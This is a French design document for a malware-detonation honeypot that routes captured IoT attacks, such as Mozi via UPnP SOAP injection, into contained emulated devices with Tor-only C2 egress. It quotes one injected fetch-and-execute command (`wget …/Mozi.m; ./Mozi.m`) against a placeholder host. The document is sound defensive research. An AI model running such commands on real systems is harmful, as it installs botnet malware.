<!-- SPDX-License-Identifier: LicenseRef-CMSD-1.0 -->
<!-- Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr> -->
<!-- Source-Disclosed License — All rights reserved except as expressly granted. -->
<!-- See LICENCE-CMSD-1.0.md for terms. -->

# Conception — Vivarium ↔ DeviceLab : détonation vivante d'une attaque (gk6 seulement)

Décidé avec le propriétaire le 2026-12-12. Suit les issues #4677 (pensionnaire résident), #4657 (seconde
charge tirée et exécutée dans le clone), #4655 (catalogue), #4650 (chaînage C2 + relais Tor), #4671 (relais par
passage), #4674 (armer/retirer). Ne réinvente pas ces briques : il les câble.

## Intention et pourquoi

Un passage capturé par le banc (ex. injection SOAP UPnP `soap.cgi?service=WANIPConn1`, ver Mozi) est aujourd'hui
décodé et alerté (bandeau #4677), mais **statique** : on lit la commande injectée (`wget http://<ip>:8088/Mozi.m;
./Mozi.m`), jamais la suite. Le propriétaire veut que l'attaque **transite un device émulateur vivant, logé dans le
vivarium** : le vivarium arme, dans DeviceLab, le device qui convient à l'exploit ; l'attaque joue EN DIRECT dans ce
clone contenu ; la charge réelle se déroule ; le C2 réel sort **uniquement par le relais transparent (Tor)**,
enregistré et alerté, **jamais exécuté par l'hôte**. On confine, on aspire, on conserve, on alerte — pas de
compréhension, pas de score.

## Contrainte structurante : gk6 UNIQUEMENT

Le fetch d'un loader hostile et la détonation de malware vivant ne tournent **que sur gk6** (le banc). gk2 (prod)
ne tire **jamais** de loader et ne détone **jamais**. La conception doit rendre ce confinement machine explicite et
vérifiable (garde au niveau du ctl + unité, pas seulement une convention). Sur gk2, la page reste en lecture :
décodage SOAP, bandeau, alertes — rien d'actif.

## Objectifs / non-objectifs / anti-objectifs

- **Objectif** : depuis un pensionnaire armé, dérouler l'attaque dans un clone DeviceLab adapté, capturer la charge
  tirée et le C2 vivant par le relais, relier charge↔C2↔dialogue dans le rapport, faire évoluer ce rapport dans le temps.
- **Non-objectif** : jouer le rôle d'un C2 (le rejeu reste un pré-rôle), noter/juger l'attaque, comprendre.
- **Anti-objectif (échec même si « ça marche »)** : un seul octet d'attaque ou de scan qui sort autrement que le C2
  par Tor ; une détonation hors gk6 ; un loader tiré par l'hôte plutôt que par le clone contenu.

## Approches considérées (device « spécifique »)

Choix du propriétaire : **les deux, générique puis fidèle.**

1. **Device générique (détonation) — d'abord.** Le clone est un ARM Linux contenu. On extrait l'URL du loader du
   SOAP ; le clone (pas l'hôte) tire la charge et la détone ; on écoute son C2 par le relais. Un seul modèle, marche
   pour toute charge téléchargée. Déjà quasi outillé : `seconde-executer NOM ID SHA FICHIER` (#4657),
   `catalogue-tirer` (#4655), `c2-armer … relais` (#4650/#4671), `capture-debut/fin`.
2. **Device fidèle par équipement — ensuite.** Le clone EST l'équipement vulnérable (miniigd/UPnP qui écoute). On
   rejoue l'injection SOAP dans le clone ; l'équipement tire et exécute lui-même le loader ; toute la chaîne joue pour
   de vrai. Un modèle par famille (WANIPConn1, Realtek picsdesc CVE-2014-8361, GPON diag_Form). Outillé par
   `secubox-devicelab-victime` (geste hors-ligne root) et les modèles `/data/lxc/devicelab-modeles`.

Modèles DeviceLab présents sur gk6 au 12/12 : `iot-telnet-busybox`, `camera-arm-openipc`.

Écartée : l'hôte (puits) tire lui-même le loader → viole « seul le C2 sort », expose l'hôte à l'infra hostile. Le
loader est toujours tiré **par le clone**, dont la seule sortie est le relais/Tor.

## Architecture

```
passage capturé (banc) ─► vivarium : pensionnaire armé (#4674)
        │  l'exploit du passage choisit le MODÈLE de device (table exploit→modèle)
        ▼
   DeviceLab : creer NOM MODELE ─► clone overlay contenu (br-devlab, nft à zéro)
        │  générique : seconde-executer (détone la charge tirée par le clone)
        │  fidèle    : rejeu de l'injection SOAP dans le service vulnérable du clone
        ▼
   relais transparent par passage (#4671) ─► C2 réel (Tor, isolé par C2)
        │  tout le reste (scan, loader direct) reste dans le clone
        ▼
   rapport : lien charge ↔ C2 ↔ dialogue, évolution dans le temps (#4677)
```

## Ce qui existe déjà (à réutiliser, ne pas dupliquer)

- Bandeau #4677 : décode les champs SOAP (`NewInternalClient`, `NewDownloadURL`, …) et relève la commande `wget`.
- `exploits.json` : reconnaît WANIPConn1, Realtek picsdesc, GPON, TR-064, Netgear (`analyste.identifier`).
- DeviceLab ctl : `creer`, `c2-armer … relais/canal`, `c2-emuler`, `catalogue-tirer`, `seconde-executer`,
  `capture-debut/fin`, `detruire` ; `secubox-devicelab-victime` ; modèles overlay.
- Relais transparent par passage (#4671/#4675), sortie C2 uniquement par Tor, isolé par C2.

## Ce qui est nouveau (le câblage + le confinement)

1. **Table exploit → modèle de device** (générique par défaut, fidèle si un modèle de la famille existe).
2. **Vivarium → DeviceLab** : armer un pensionnaire déclenche la demande DeviceLab (unité `.path` existante), passe
   le passage + l'URL loader (non masquée, lue du `.bin` au moment du geste, **jamais persistée en clair** dans un
   rapport lisible par tous).
3. **Extraction URL loader** comme champ de premier ordre : masqué (`schéma://<ip>:port/chemin`) pour l'affichage ;
   réel seulement sur le chemin gk6 du geste.
4. **Garde gk6** : le ctl refuse `seconde-executer` / tout fetch de loader si la machine n'est pas le banc (marqueur
   de rôle explicite, pas une heuristique de nom d'hôte) ; audité.
5. **Rapport évolutif** : `evolution` (réservé null aujourd'hui dans le bandeau) porte l'historique charge/comportement.

## Confinement (CSPN)

- Egress du clone : relais/Tor seulement ; nft du clone à DROP par défaut (déjà posé par `prep`).
- Le loader est tiré par le clone, jamais par l'hôte ; l'hôte ne compose rien (le C2 émulé ne parle qu'à la victime).
- Détonation bornée : `RuntimeMaxSec` du clone (300 s aujourd'hui) ; keepalive permanent accepté car on
  enregistre et alerte seulement (décision #4677).
- Chaque geste (armer, créer, détoner, C2) écrit une ligne `audit.log` ; autorisations C2 sous `/run` root-only.
- Jamais sur gk2.

## Découpage (plans séparés, un par lot)

- **Lot A (sûr, maintenant)** : champ « loader » masqué de premier ordre dans bandeau + rapport ; table
  exploit→modèle ; garde gk6 dans le ctl. Aucune détonation. Testable sans clone.
- **Lot B** : vivarium → DeviceLab (armer un pensionnaire crée le clone du bon modèle, relais armé, détonation
  générique de la charge tirée, C2 par le relais) — sur gk6.
- **Lot C** : devices fidèles par famille (`victime` WANIPConn1/Realtek/GPON), rejeu de l'injection dans le clone.
- **Lot D** : rapport évolutif (charge↔C2↔dialogue dans le temps).

## À trancher par le propriétaire

1. Le loader est tiré **par le clone** (position retenue ici) — confirmer qu'on ne veut jamais que l'hôte le tire.
2. Device générique par défaut quand aucune famille fidèle n'existe : OK ?
3. Keepalive permanent du résident (#4677) : borne de vie du clone (300 s) ou vraiment permanent tant qu'armé ?
